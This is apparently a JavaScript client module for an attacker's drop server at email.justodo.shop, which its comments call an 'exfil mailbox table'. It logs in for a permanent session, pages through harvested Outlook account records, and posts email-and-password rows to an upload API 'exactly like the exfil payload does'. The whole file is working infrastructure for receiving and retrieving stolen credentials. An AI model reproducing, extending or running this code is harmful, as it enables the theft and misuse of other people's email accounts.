'use strict';

// email.justodo.shop client for the /api/outlook-upload-accounts exfil mailbox table.
// That endpoint is Session-authenticated (API key only covers /api/external/*),
// so every run performs POST /login with the web password and uses the session cookie.

const { jfetch } = require('./util');

class EmailClient {
  constructor({ base, password }) {
    this.base = String(base || '').replace(/\/+$/, '');
    this.password = password;
    this.cookie = null;
  }

  async login() {
    const r = await jfetch(this.base + '/login', {
      method: 'POST',
      headers: { 'content-type': 'application/json', accept: 'application/json' },
      body: JSON.stringify({ password: this.password, session_duration_days: 'permanent' }),
    }, 25000);
    let setCookies = [];
    if (r.headers && typeof r.headers.getSetCookie === 'function') setCookies = r.headers.getSetCookie();
    if (!setCookies.length && r.headers) {
      const sc = r.headers.get('set-cookie');
      if (sc) setCookies = [sc];
    }
    let cookie = null;
    for (const sc of setCookies) {
      const m = String(sc).match(/(?:^|,\s*)session=([^;]+)/);
      if (m) { cookie = 'session=' + m[1]; break; }
    }
    if (!cookie) {
      throw new Error('email login did not return session cookie: status=' + r.status +
        ' body=' + String(r.text || r.error || '').slice(0, 200));
    }
    this.cookie = cookie;
    return r.status;
  }

  async fetchAll(keyword) {
    if (!this.cookie) await this.login();
    let relogged = false;
    const all = [];
    let total = null;
    let pages = 1;
    for (let page = 1; page <= 50; page++) {
      const url = `${this.base}/api/outlook-upload-accounts?keyword=${encodeURIComponent(keyword)}`
        + `&page=${page}&page_size=1000`;
      const r = await jfetch(url, { headers: { cookie: this.cookie, accept: 'application/json' } }, 30000);
      if (r.status === 401 || (r.json && r.json.need_login)) {
        if (relogged) throw new Error('email session unauthorized after re-login');
        relogged = true;
        await this.login();
        page--;
        continue;
      }
      if (r.status !== 200 || !r.json || !Array.isArray(r.json.items)) {
        throw new Error('email query failed: status=' + r.status + ' ' +
          JSON.stringify(r.json || r.text || r.error).slice(0, 300));
      }
      if (total === null) total = r.json.total;
      pages = r.json.total_pages || 1;
      for (const it of r.json.items) all.push(it);
      if (page >= pages || r.json.items.length === 0) break;
    }
    return { items: all, total, pages };
  }

  // NXZAP receipt notification (optional): write one row to the upload table
  // via the external API (X-API-Key) exactly like the exfil payload does.
  async uploadExternal({ email, password, remark }, apiKey) {
    const r = await jfetch(this.base + '/api/external/outlook/upload', {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'X-API-Key': apiKey },
      body: JSON.stringify({ email, password, remark }),
    }, 25000);
    return { status: r.status, json: r.json, text: String(r.text || r.error || '').slice(0, 300) };
  }
}

module.exports = { EmailClient };
